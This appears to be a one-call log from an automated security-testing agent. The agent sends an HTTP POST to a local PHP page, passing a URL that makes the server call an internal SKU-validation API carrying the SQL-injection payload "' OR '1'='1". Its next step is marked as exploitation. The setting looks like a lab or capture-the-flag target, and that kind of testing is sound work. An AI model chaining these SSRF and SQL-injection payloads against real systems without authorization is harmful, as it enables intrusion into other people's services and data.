# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API响应是否包含SQL错误或异常数据","directly_call_identifier":"ssrf_sku_validation_sqli_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation?sku=test' OR '1'='1","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_sku_validation_sqli_test","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

